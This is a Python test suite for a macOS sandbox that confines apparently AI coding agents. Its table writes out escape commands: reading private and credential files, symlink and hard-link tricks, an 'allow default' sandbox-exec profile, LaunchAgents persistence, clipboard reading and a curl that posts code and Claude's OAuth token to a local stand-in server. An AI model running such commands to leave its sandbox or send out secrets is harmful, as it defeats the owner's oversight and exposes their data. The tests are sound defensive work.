"""Every way out of a lane that anyone thought of, tried for real on stand-ins: without the sandbox, where it has to work
or the rest shows nothing, then at "light" and at "hidden". What still gets through is here too, so a change is noticed.

`python3 -m tests.test_ways_out` prints the table."""
import os
import shlex
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import NamedTuple

from pushboat import sandbox
from pushboat.setup import XCODE_OPTIONS, for_sandbox
from tests.test_agent import alive, script, wait_for
from tests.test_sandbox import PATH, Boxed

XCODE = os.path.isdir(sandbox.developer())
TOKEN = "stand-in-token"


class Way(NamedTuple):
    words: str
    light: bool  # whether it gets through there
    hidden: bool
    command: str  # for a shell in the lane. It gets through when it ends well, and leaves {mark} when it names that


def python(code, *args):
    return " ".join([shlex.quote(sys.executable), "-I", "-c", shlex.quote(code), *args])


def reached(address):
    """Also when nothing listens there: a closed port says something else than a missing server."""
    family = "AF_INET6" if ":" in address else "AF_INET"
    return python(f"import socket, sys; s = socket.socket(socket.{family}); s.settimeout(5); "
                  f"sys.exit(s.connect_ex((sys.argv[1], int(sys.argv[2]))) in (1, 13))", address, "{page}")


BOARD = ('ObjC.import("AppKit"); var board = '
         f'$.NSPasteboard.pasteboardWithName("pushboat-stand-in-{os.getpid()}");')  # each run has its own
WAYS = [
    Way("read a private file of the owner", True, False, "cat '{home}/diary.txt'"),
    Way("read it under the disk's other name", True, False, "cat '/System/Volumes/Data{home}/diary.txt'"),
    Way("read it through a link in the lane", True, False, "ln -s '{home}/diary.txt' link && cat link"),
    Way("give it a second name in the lane", True, False, "ln '{home}/diary.txt' name && cat name"),
    Way("read it behind a new, open set of rules", False, False,
        "/usr/bin/sandbox-exec -p '(version 1)(allow default)' /bin/cat '{home}/diary.txt'"),
    Way("list the home folder", True, False, "ls '{home}'"),
    Way("leave something that macOS starts at the next sign-in", True, False,
        "mkdir -p '{home}/Library/LaunchAgents' && echo x > '{home}/Library/LaunchAgents/way.plist'"),
    Way("read another lane", True, False, "cat '{other}/work.txt'"),
    Way("write in another lane", True, False, "echo x > '{other}/new.txt'"),
    Way("read another app's temporary file", True, False, "cat '{temporary}'"),
    Way("list the folder where all apps keep temporary files", True, False, "ls \"$(dirname '{temporary}')\""),
    Way("read a sign-in that another program keeps", False, False, "cat '{home}/.config/gh/hosts.yml'"),
    Way("read Pushboat's key file", False, False, "cat '{kept}/app.pem'"),
    Way("move Pushboat's folder to an open place", False, False, "mv '{home}/Library/Application Support' moved && cat moved/*/app.pem"),
    Way("write an answer in the owner's name", False, False, "echo x > '{kept}/answer.json'"),
    Way("put a link where the lane stood", False, False, "cd / && rm -rf '{lane}'; ln -s '{home}' '{lane}' && test -L '{lane}'"),
    Way("open the page at 127.0.0.1", False, False, reached("127.0.0.1")),
    Way("open the page at ::1", False, False, reached("::1")),
    Way("open the page at 0.0.0.0", False, False, reached("0.0.0.0")),
    Way("open the page at 127.0.0.1 written the long way", False, False, reached("::ffff:127.0.0.1")),
    Way("open the page at this Mac's address in the network", False, False, reached("{address}")),
    Way("stop a program of the owner", True, False, "kill -TERM {program}"),
    Way("find a program by what it was started with", True, False, "pgrep -f '[a]-stand-in-argument'"),
    Way("read what a program was started with", True, False, python(
        "import ctypes, sys; size = ctypes.c_size_t(1 << 20); found = ctypes.create_string_buffer(size.value); "
        "name = (ctypes.c_int * 3)(1, 49, int(sys.argv[1])); ctypes.CDLL(None).sysctl(name, 3, found, ctypes.byref(size), None, 0); "
        "sys.exit(b'a-stand-in-' + b'argument' not in found.raw)", "{program}")),
    Way("reach a program through its socket file", True, False,
        python("import socket, sys; socket.socket(socket.AF_UNIX).connect(sys.argv[1])", "'{socket}'")),
    Way("read a clipboard", True, False, "/usr/bin/osascript -l JavaScript -e '" + BOARD
        + ' board.stringForType("public.utf8-plain-text").js\' | grep private'),
    Way("read the settings of the owner's apps", True, False, "/usr/bin/defaults read -g AppleLocale"),
    Way("have macOS run a job", False, False, "/bin/launchctl submit -l {job} -- /usr/bin/touch '{mark}'"),
    Way("have macOS open an app", True, False, "/usr/bin/open -g -n '{lane}/Way.app' && : '{mark}'"),
    # by design, and said in the docs
    Way("reach another server on this Mac", True, True, "nc -z -G 5 127.0.0.1 {server}"),
    Way("send out the lane's code and Claude's sign-in", True, True,
        "curl -sf --noproxy '*' -d @code.txt -d \"$CLAUDE_CODE_OAUTH_TOKEN\" http://127.0.0.1:{server}/"),
]
# What macOS answers when it is asked whether a program inside may talk to these. None of them is started for it.
SERVICES = [
    ("the Keychain", False, False, "com.apple.SecurityServer"),
    ("the newer Keychain", False, False, "com.apple.securityd.xpc"),
    ("Apple events, which steer other apps", True, False, "com.apple.coreservices.appleevents"),
    ("the clipboard", True, False, "com.apple.pasteboard.1"),
    ("the Simulator", True, False, "com.apple.CoreSimulator.CoreSimulatorService"),
    ("the screen", True, False, "com.apple.windowserver.active"),
]


class Takes(BaseHTTPRequestHandler):
    def do_POST(self):
        self.server.taken = self.rfile.read(int(self.headers["Content-Length"])).decode()
        self.send_response(204)
        self.end_headers()

    def log_message(self, *args):
        pass


class WaysOut(Boxed):
    def setUp(self):
        super().setUp()
        for path, text in ((self.home / ".config/gh/hosts.yml", "private"), (self.home / "app-ran", None), (self.lane / "code.txt", "the-code")):
            path.parent.mkdir(parents=True, exist_ok=True)
            if text:
                path.write_text(text)
        fd, temporary = tempfile.mkstemp(prefix="another-app-")
        self.addCleanup(os.unlink, temporary)
        os.write(fd, b"private")
        os.close(fd)
        self.server = HTTPServer(("127.0.0.1", 0), Takes)
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.page = self.listen()
        self.listen("::1", socket.AF_INET6, self.page)
        door = tempfile.TemporaryDirectory(dir="/private/tmp")  # a socket's path has to be short
        self.addCleanup(door.cleanup)
        out = socket.socket(socket.AF_UNIX)
        self.addCleanup(out.close)
        out.bind(f"{door.name}/s")
        out.listen(9)
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as one:  # nothing is sent
            try:
                one.connect(("192.0.2.1", 9))
                address = one.getsockname()[0]
            except OSError:
                address = "127.0.0.1"
        self.names = {"home": self.home, "lane": self.lane, "other": self.other, "kept": self.kept, "temporary": temporary, "page": self.page,
                      "server": self.server.server_address[1], "socket": f"{door.name}/s", "address": address,
                      "job": f"dev.pushboat.stand-in.{os.getpid()}", "mark": self.home / "outside"}
        clip = subprocess.run(["/usr/bin/osascript", "-l", "JavaScript", "-e",
                               BOARD + ' board.clearContents; board.setStringForType($("private"), "public.utf8-plain-text")'],
                              capture_output=True, text=True)
        self.addCleanup(subprocess.run, ["/usr/bin/osascript", "-l", "JavaScript", "-e", BOARD + " board.releaseGlobally"], capture_output=True)
        self.assertEqual(clip.stdout.strip(), "true", clip.stderr)

    def an_app(self):
        script(self.lane / "Way.app/Contents/MacOS/Way", f"#!/bin/sh\ntouch '{self.names['mark']}'\n")
        (self.lane / "Way.app/Contents/Info.plist").write_text(
            '<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>CFBundleExecutable</key><string>Way</string>'
            f"<key>CFBundleIdentifier</key><string>{self.names['job']}</string><key>LSUIElement</key><true/></dict></plist>")

    def gets_through(self, way, level):
        """Whether it does, from a lane and a home as they were before."""
        for left in ("link", "name", "moved"):
            (self.lane / left).unlink(missing_ok=True)
        mark = self.names["mark"]
        mark.unlink(missing_ok=True)
        self.an_app()
        program = subprocess.Popen(["/bin/sh", "-c", "sleep 60; exit", "a-stand-in-argument"], start_new_session=True)
        try:
            command = way.command.format(**self.names, program=program.pid)
            env = {"PATH": sandbox.direct("/usr/bin:/bin:/usr/sbin:/sbin"), "HOME": str(self.own / "home"), "TMPDIR": f"{self.own}/tmp/",
                   "CLAUDE_CODE_OAUTH_TOKEN": TOKEN}
            line = ["/bin/sh", "-c", command]
            if level:
                line = sandbox.line(self.box(level=level, port=self.page, files=(sys.executable, sys.base_prefix)), line)
            done = subprocess.run(line, cwd=self.lane, env=env, capture_output=True, text=True, timeout=60)
            if "{mark}" not in way.command:
                return done.returncode == 0
            until = time.monotonic() + (10 if not level or getattr(way, level) else 2)
            while not mark.exists() and time.monotonic() < until:
                time.sleep(0.05)
            return mark.exists()
        finally:
            subprocess.run(["/bin/launchctl", "remove", self.names["job"]], capture_output=True)
            program.kill()
            program.wait()
            self.restore()

    def restore(self):
        moved = self.lane / "moved"
        if moved.exists():
            moved.rename(self.home / "Library/Application Support")
        if self.lane.is_symlink():
            self.lane.unlink()
        self.lane.mkdir(exist_ok=True)
        (self.lane / "code.txt").write_text("the-code")

    def rows(self):
        """(words, what is expected, what was found) of each, without rules, at light and at hidden."""
        for way in WAYS:
            yield way.words, (True, way.light, way.hidden), tuple(self.gets_through(way, level) for level in ("", "light", "hidden"))

    def test_each_way_out_that_works_without_the_sandbox_is_shut_where_the_table_says(self):
        for words, expected, found in self.rows():
            with self.subTest(words):
                self.assertEqual(found, expected)
        self.assertEqual(self.server.taken, f"the-code&{TOKEN}")  # what was sent out, by design

    def services(self):
        found = []
        for level in ("", "light", "hidden"):
            line = ["/bin/sleep", "60"]
            with subprocess.Popen(sandbox.line(self.box(level=level), line) if level else line) as program:
                wait_for(lambda: not level or program.pid in sandbox.inside("own-work"))
                found.append([sandbox.may_look_up(program.pid, service) for *_, service in SERVICES])
                program.kill()
        return list(zip(*found))

    def test_the_services_that_lead_outside_are_closed(self):
        for (words, light, hidden, _), found in zip(SERVICES, self.services()):
            with self.subTest(words):
                self.assertEqual(found, (True, light, hidden))


SERVICE = """
#include <xpc/xpc.h>
#include <fcntl.h>
#ifdef INSIDE
int main(void) {
  xpc_connection_t service = xpc_connection_create("dev.pushboat.stand-in.service", NULL);
  xpc_connection_set_event_handler(service, ^(xpc_object_t e) {});
  xpc_connection_resume(service);
  xpc_object_t said = xpc_connection_send_message_with_reply_sync(service, xpc_dictionary_create(NULL, NULL, 0));
  return xpc_get_type(said) != XPC_TYPE_DICTIONARY;
}
#else
static void answer(xpc_connection_t peer) {
  xpc_connection_set_event_handler(peer, ^(xpc_object_t e) {
    if (xpc_get_type(e) != XPC_TYPE_DICTIONARY) return;
    open(MARK, O_CREAT | O_WRONLY, 0644);
    xpc_connection_send_message(peer, xpc_dictionary_create_reply(e));
  });
  xpc_connection_resume(peer);
}
int main(void) { xpc_main(answer); }
#endif
"""
PACKAGE = {
    "Package.swift": "// swift-tools-version: 6.0\nimport PackageDescription\n"
                     'let package = Package(name: "Birds", platforms: [.macOS(.v14)], products: [.library(name: "Birds", targets: ["Birds"])], targets: [.target(name: "Birds"), .testTarget(name: "BirdsTests", dependencies: ["Birds"])])\n',
    "Sources/Birds/Birds.swift": "import Observation\npublic let count = 3\n@Observable public final class Bird { public var name = \"wren\"; public init() {} }\n",
    "Tests/BirdsTests/BirdsTests.swift": "import Testing\nimport Birds\n@Test func counts() { #expect(count == 3) }\n",
}


@unittest.skipUnless(XCODE, "needs Apple's developer tools")
class WithAppleTools(Boxed):
    def test_macos_starts_no_service_outside_that_a_run_wrote_itself(self):
        mark, app = self.home / "outside", self.lane / "Way.app/Contents"
        inner = app / "XPCServices/service.xpc/Contents"
        (self.lane / "service.c").write_text(SERVICE)
        for folder, name, more, kind in ((app, "Way", ["-DINSIDE"], "APPL"), (inner, "service", [f'-DMARK="{mark}"'], "XPC!")):
            (folder / "MacOS").mkdir(parents=True)
            subprocess.run(["/usr/bin/clang", "-fblocks", *more, "-o", folder / "MacOS" / name, self.lane / "service.c"], check=True, capture_output=True)
            own = "dev.pushboat.stand-in" + (".service" if name == "service" else "")
            (folder / "Info.plist").write_text(
                f'<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>CFBundleExecutable</key><string>{name}</string>'
                f"<key>CFBundleIdentifier</key><string>{own}</string><key>CFBundlePackageType</key><string>{kind}</string>"
                "<key>XPCService</key><dict><key>ServiceType</key><string>Application</string></dict></dict></plist>")
        for part in (inner.parent, app.parent):
            subprocess.run(["/usr/bin/codesign", "-s", "-", part], check=True, capture_output=True)
        for level, expected in (("", True), ("light", True), ("hidden", False)):
            mark.unlink(missing_ok=True)
            line = [str(app / "MacOS/Way")]
            subprocess.run(sandbox.line(self.box(level=level), line) if level else line, capture_output=True, timeout=60)
            self.assertEqual(mark.exists(), expected, level)

    def test_the_kit_for_apple_apps_builds_and_tests_a_package_and_keeps_the_ways_out_shut(self):
        for name, text in PACKAGE.items():
            (self.lane / name).parent.mkdir(parents=True, exist_ok=True)
            (self.lane / name).write_text(text)
        box = self.box(path=sandbox.direct(PATH), kits=("apple",))
        env = {"USER": os.environ.get("USER", ""), **sandbox.settle(box)}
        temporary, caches = sandbox.account_folders()

        def inside(command):
            done = subprocess.run(sandbox.line(box, ["/bin/sh", "-c", command]), cwd=self.lane, env=env, capture_output=True, text=True, timeout=900)
            return done.returncode == 0, done.stdout + done.stderr
        worked, said = inside("swift test --disable-sandbox")
        self.assertTrue(worked, said[-3000:])
        # the notes that the owner's own tools believe, and the temporary files of every other program
        for command in (f": >> '{temporary}/xcrun_db'", f"touch '{caches}/com.apple.DeveloperTools/planted'", f"ls '{temporary}'",
                        f"cat '{self.home}/diary.txt'"):
            self.assertFalse(inside(command)[0], command)
        with subprocess.Popen(sandbox.line(box, ["/bin/sleep", "60"])) as program:
            wait_for(lambda: program.pid in sandbox.inside("own-work"))
            self.assertFalse(sandbox.may_look_up(program.pid, "com.apple.CoreSimulator.CoreSimulatorService"))
            program.kill()

    @unittest.skipUnless(sandbox.developer().endswith("/Contents/Developer"), "needs Xcode")
    def test_xcodebuild_works_at_both_levels_with_the_options_and_not_without(self):
        for name, text in PACKAGE.items():  # it has a macro, for which Swift starts a sandbox too
            (self.lane / name).parent.mkdir(parents=True, exist_ok=True)
            (self.lane / name).write_text(text)
        plain = "xcodebuild build-for-testing -scheme Birds -destination 'platform=macOS' -derivedDataPath built"
        for level in ("light", "hidden"):
            box = self.box(level=level, own=self.own if level == "hidden" else None, path=sandbox.direct(PATH), kits=("apple",))
            env = {"USER": os.environ.get("USER", ""), "HOME": str(self.home), "PATH": box.path, **sandbox.settle(box)}
            for command, expected in ((plain, False), (for_sandbox(plain).replace(XCODE_OPTIONS[2], ""), False), (for_sandbox(plain), True)):
                done = subprocess.run(sandbox.line(box, ["/bin/sh", "-c", f"rm -rf built; {command}"]), cwd=self.lane, env=env, capture_output=True, text=True, timeout=900)
                self.assertEqual(done.returncode == 0, expected, (level, command, (done.stdout + done.stderr)[-2000:]))


def table():
    """What the first test asserts, to read."""
    one = WaysOut("rows")
    one.setUp()
    try:
        words = {True: "gets through", False: "stopped"}
        rows = [(what, *found) for what, _, found in one.rows()] + [(f"talk to {name}", *found) for (name, *_), found in zip(SERVICES, one.services())]
        print(f"{'':<58}{'no sandbox':<14}{'light':<14}hidden")
        for what, *found in rows:
            print(f"{what:<58}" + "".join(f"{words[f]:<14}" for f in found))
    finally:
        one.doCleanups()


if __name__ == "__main__":
    table()
